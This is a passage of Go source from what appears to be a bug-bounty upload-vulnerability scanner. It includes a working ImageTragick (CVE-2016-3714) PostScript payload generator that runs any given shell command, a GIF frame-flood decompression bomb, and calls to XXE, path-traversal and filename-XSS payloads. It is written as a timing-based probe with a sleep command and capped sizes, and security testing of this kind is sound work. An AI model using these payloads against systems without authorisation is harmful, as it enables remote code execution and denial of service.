// benignControlPNG is a genuinely honest small PNG (declared dimensions
// match its real pixel data) -- used as pngDimensionBombPayload's
// baseline control. Deliberately the SAME real pixel dimensions as the
// bomb's own real (undeclared-huge) content, so the control is close in
// on-disk byte size to the bomb -- isolating "does this specific file's
// declared dimensions cause a processing delay" from "is a slightly
// different file size alone enough to explain any delay" (a few extra
// header bytes of network transfer is milliseconds, not the multi-
// second gap bombDelayFloor requires, but keeping sizes close removes
// even that residual doubt).
func benignControlPNG(marker string, dim int) payload {
	img := image.NewNRGBA(image.Rect(0, 0, dim, dim))
	uniform := color.NRGBA{R: 20, G: 20, B: 20, A: 255}
	for y := 0; y < dim; y++ {
		for x := 0; x < dim; x++ {
			img.SetNRGBA(x, y, uniform)
		}
	}
	var buf bytes.Buffer
	_ = png.Encode(&buf, img)
	return payload{
		category:    "timing baseline (not reported)",
		filename:    "bbtool-baseline-" + marker + ".png",
		contentType: "image/png",
		content:     buf.Bytes(),
	}
}

// gifFrameCount is deliberately conservative (not the tens of thousands
// a real "GIF flooding" bomb might use) -- see gifFrameFloodPayload's
// doc comment.
const gifFrameCount = 3000

// gifFrameFloodPayload builds a GIF with gifFrameCount frames, each a
// trivial 1x1 pixel -- cheap for THIS process to encode/hold in memory
// (a real stdlib gif.EncodeAll call, no manual byte-patching needed,
// unlike the PNG case above where avoiding a huge in-memory buffer
// required it), but a large frame COUNT some image-processing
// pipelines iterate over in full even to generate a single static
// thumbnail/preview -- HackerOne #400 "GIF flooding". gifFrameCount=
// 3000 (not the tens of thousands a maximally abusive real bomb might
// use) is a deliberate, conservative choice for the same reason
// craftHugeDimensionPNG's fakeDim is capped well below the theoretical
// max: enough to reveal a real processing-time anomaly without being
// catastrophic against a genuinely vulnerable real target.
func gifFrameFloodPayload(marker string) payload {
	return payload{
		category:       "image decompression bomb (GIF frame flood)",
		filename:       "bbtool-test-" + marker + ".gif",
		contentType:    "image/gif",
		content:        craftFrameFloodGIF(gifFrameCount),
		severity:       SeverityMedium,
		bombBased:      true,
		controlPayload: func(m string) payload { return benignControlGIF(m, 3) },
	}
}

func craftFrameFloodGIF(frameCount int) []byte {
	palette := color.Palette{color.Black, color.White}
	g := &gif.GIF{
		Image: make([]*image.Paletted, frameCount),
		Delay: make([]int, frameCount),
	}
	frame := image.NewPaletted(image.Rect(0, 0, 1, 1), palette)
	frame.SetColorIndex(0, 0, 0)
	for i := 0; i < frameCount; i++ {
		g.Image[i] = frame // every frame can safely share the same tiny, immutable Paletted image -- gif.EncodeAll only reads it
		g.Delay[i] = 0
	}
	var buf bytes.Buffer
	if err := gif.EncodeAll(&buf, g); err != nil {
		return nil
	}
	return buf.Bytes()
}

// benignControlGIF is a genuinely small, few-frame GIF used as
// gifFrameFloodPayload's baseline control. Disclosed limitation: unlike
// the PNG bomb/control pair above, this control's on-disk byte size is
// necessarily much smaller than the bomb's (a few-thousand-frame GIF
// has meaningfully more per-frame encoding overhead than a 3-frame one,
// and there's no way to pad a "normal" GIF up to a comparable frame
// count without that padding BEING the technique under test) -- the
// two-independent-baseline-sample stability check still applies in
// full (both baseline samples use this SAME control, so a volatile
// target is still caught), it's specifically the byte-size-parity
// reasoning benignControlPNG documents that doesn't fully carry over
// here. bombDelayFloor's multi-second absolute floor is large enough
// that a few extra KB of network transfer time can't plausibly explain
// a false positive on its own.
func benignControlGIF(marker string, frameCount int) payload {
	return payload{
		category:    "timing baseline (not reported)",
		filename:    "bbtool-baseline-" + marker + ".gif",
		contentType: "image/gif",
		content:     craftFrameFloodGIF(frameCount),
	}
}

// imageTragickPostScript builds a PostScript program using Ghostscript's
// "%pipe%" output device to run a shell command -- the ImageTragick-
// class RCE (CVE-2016-3714 and its later incomplete-patch variants,
// e.g. HackerOne #422944 Kit CRM and #403417 SEMrush, the identical bug
// reported twice: an image-upload feature backed by ImageMagick, with
// the Ghostscript delegate not disabled for EPS/PS/PDF/XPS, processes a
// file by its MAGIC BYTES/content, not its declared extension/
// Content-Type, so a file named "photo.jpg" containing this PostScript
// program still gets executed by the Ghostscript delegate). Matches the
// exact PoC structure from the SEMrush report. When runCommand is
// false, the %pipe% line is replaced with an equal-length inert comment
// instead -- used to build a byte-size-matched benign control (see
// benignControlPNG's doc comment for the identical byte-size-parity
// reasoning applied to the PNG dimension bomb).
func imageTragickPostScript(command string, runCommand bool) []byte {
	line := fmt.Sprintf("mark /OutputFile (%%pipe%%%s) currentdevice putdeviceprops", command)
	if !runCommand {
		line = "% " + strings.Repeat("x", len(line)-2) // same length, inert comment -- no %pipe% device invocation at all
	}
	return []byte("%!PS\n" +
		"userdict /setpagedevice undef\n" +
		"legal\n" +
		"{ null restore } stopped { pop } if\n" +
		"legal\n" +
		line + "\n")
}

// imageTragickPayload builds the ImageTragick RCE upload payload asking
// the shell to sleep for delaySeconds, disguised as a JPEG (the
// filename/Content-Type a real ImageMagick-backed pipeline expects;
// its actual content is real PostScript). imageTragickProbe calls this
// fresh for each confirmation round with a different delaySeconds, so
// the static entry payloadsFor puts in the list is really just a
// trigger for Test()'s imageTragickBased branch -- see that field's
// doc comment.
func imageTragickPayload(marker string, delaySeconds int) payload {
	content := imageTragickPostScript(fmt.Sprintf("bash -c 'sleep %d'", delaySeconds), true)
	return payload{
		category:          "ImageTragick (ImageMagick/Ghostscript) RCE via disguised PostScript upload",
		filename:          "bbtool-test-" + marker + ".jpg",
		contentType:       "image/jpeg",
		content:           content,
		severity:          SeverityCritical,
		imageTragickBased: true,
		controlPayload:    func(m string) payload { return imageTragickControlPayload(m, delaySeconds) },
	}
}

// imageTragickControlPayload is the benign, byte-size-matched control
// used to establish this target's own baseline upload/processing
// timing before the real payload is ever tried -- same overall
// structure and length as imageTragickPayload's output at the same
// delaySeconds, but with no %pipe% device invocation at all.
func imageTragickControlPayload(marker string, delaySeconds int) payload {
	content := imageTragickPostScript(fmt.Sprintf("bash -c 'sleep %d'", delaySeconds), false)
	return payload{
		category:    "timing baseline (not reported)",
		filename:    "bbtool-baseline-" + marker + ".jpg",
		contentType: "image/jpeg",
		content:     content,
	}
}

// sizeLimitPayload uploads a moderately large, entirely benign file to
// check whether the server enforces any upload size limit at all.
func sizeLimitPayload(marker string) payload {
	content := make([]byte, 10*1024*1024) // 10MB of zero bytes
	return payload{
		category:           "upload size-limit check",
		filename:           "bbtool-sizetest-" + marker + ".bin",
		contentType:        "application/octet-stream",
		content:            content,
		severity:           SeverityInfo,
		observationalTitle: "10MB upload accepted",
		observationalDesc:  "A 10MB file was accepted without any apparent size restriction. Absence of a size limit can enable storage-exhaustion denial of service.",
	}
}

// techFromPageURL infers exec-language tech tags directly from the
// unambiguous file-extension convention a page/form-action URL itself
// already uses -- a PHP/ASP(X)/JSP file is traditionally served by the
// server DIRECTLY EXECUTING the file found at that exact path (unlike a
// modern framework's extensionless API route), so a URL literally
// ending in ".php" is real, DIRECT evidence of the server-side
// language, entirely independent of (and often more reliable than)
// header/cookie/Wappalyzer-based fingerprinting, which needs the server
// to have left an identifying Server/X-Powered-By header or session-
// cookie name -- a generic/stripped shared host commonly doesn't. Found
// live (2026-09-28): dssectrainer.24livehost.com's own detected tech
// was just ["Apache HTTP Server","Bootstrap"] -- no PHP at all -- so
// the entire exec-payload matrix silently never ran against its real
// upload form, even though the exact page under test was literally
// "edit.php?id=16". ".do"/".action" are the classic Struts/Spring MVC
// URL-mapping convention -- a real, standard, well-known signal, not a
// guess -- included alongside the more obvious JSP extensions. No
// signal exists here for Node.js/Express: unlike these three, it has no
// traditional "URL path == server file" convention to read a signal
// from at all (see techAliases' own doc comment for the same point
// applied to header-based fingerprinting).
func techFromPageURL(urls ...string) []string {
	seen := map[string]bool{}
	var out []string
	add := func(tag string) {
		if !seen[tag] {
			seen[tag] = true
			out = append(out, tag)
		}
	}
	for _, raw := range urls {
		if raw == "" {
			continue
		}
		u, err := url.Parse(raw)
		if err != nil {
			continue
		}
		switch strings.ToLower(path.Ext(u.Path)) {
		case ".php", ".php3", ".php4", ".php5", ".php7", ".phtml":
			add("PHP")
		case ".asp", ".aspx":
			add("ASP.NET")
		case ".jsp", ".jspx", ".do", ".action":
			add("Java (Servlet container)")
		}
	}
	return out
}

// payloadsFor builds the full set of proof-of-concept payloads to try
// against one form, based on the host's fingerprinted tech PLUS
// whatever techFromPageURL can additionally read directly off urls (the
// page URL, the form's action URL, ...) -- see that function's own doc
// comment for why this is a real, separate signal, not a duplicate of
// tech. The stack-agnostic checks (SVG, path traversal, special
// filenames, filename-based XSS/injection, EICAR, size limit) always
// run; the extension/content-type/magic-byte bypass matrix only runs
// for recognized executable-language stacks (defaulting to none if
// nothing matches at all -- there's no safe generic "assume PHP"
// fallback here the way the fuzzer can assume a bare wordlist).
func payloadsFor(tech []string, urls ...string) []payload {
	tech = append(append([]string{}, tech...), techFromPageURL(urls...)...)
	marker := randomMarker()
	var out []payload

	seen := map[string]bool{}
	addKey := func(key string) {
		spec, ok := execExtensionsByTech[key]
		if !ok || seen[key] {
			return
		}
		seen[key] = true
		out = append(out, execPayloadSet(key, spec, marker)...)
	}
	for _, t := range tech {
		// techAliases generalizes the old WordPress-always-runs-on-PHP
		// special case: a specific, well-known named framework/CMS/
		// app-server (Laravel, Spring, Umbraco, Express, ...) that
		// webenum's fingerprint() or webanalyze's real Wappalyzer
		// database reports implies its underlying execution engine even
		// when the bare engine name itself ("PHP", "Java (Servlet
		// container)", "ASP.NET") was never separately tagged -- see
		// techAliases' own doc comment. A tag that already IS one of
		// execExtensionsByTech's own keys (e.g. the bare "PHP" tag
		// webenum's fingerprint() itself can emit) still works via the
		// fallback addKey(t) below, since techAliases[t] simply misses.
		if aliases, ok := techAliases[t]; ok {
			for _, key := range aliases {
				addKey(key)
			}
			continue
		}
		addKey(t)
	}

	out = append(out, svgPayload(marker))
	out = append(out, svgXXEPayload(marker))
	out = append(out, mimeSniffPayload(marker))
	out = append(out, pathTraversalPayload(marker))
	out = append(out, specialFilenamePayloads(marker)...)
	out = append(out, rtlOverrideFilenamePayload(marker))
	out = append(out, filenameXSSPayload(marker))
	out = append(out, pngDimensionBombPayload(marker))
	out = append(out, gifFrameFloodPayload(marker))
	out = append(out, imageTragickPayload(marker, imageTragickSleepSeconds))
	out = append(out, filenameTimingInjectionPayload(marker, 6))
	out = append(out, eicarPayload(marker))
	out = append(out, sizeLimitPayload(marker))
	return out
}
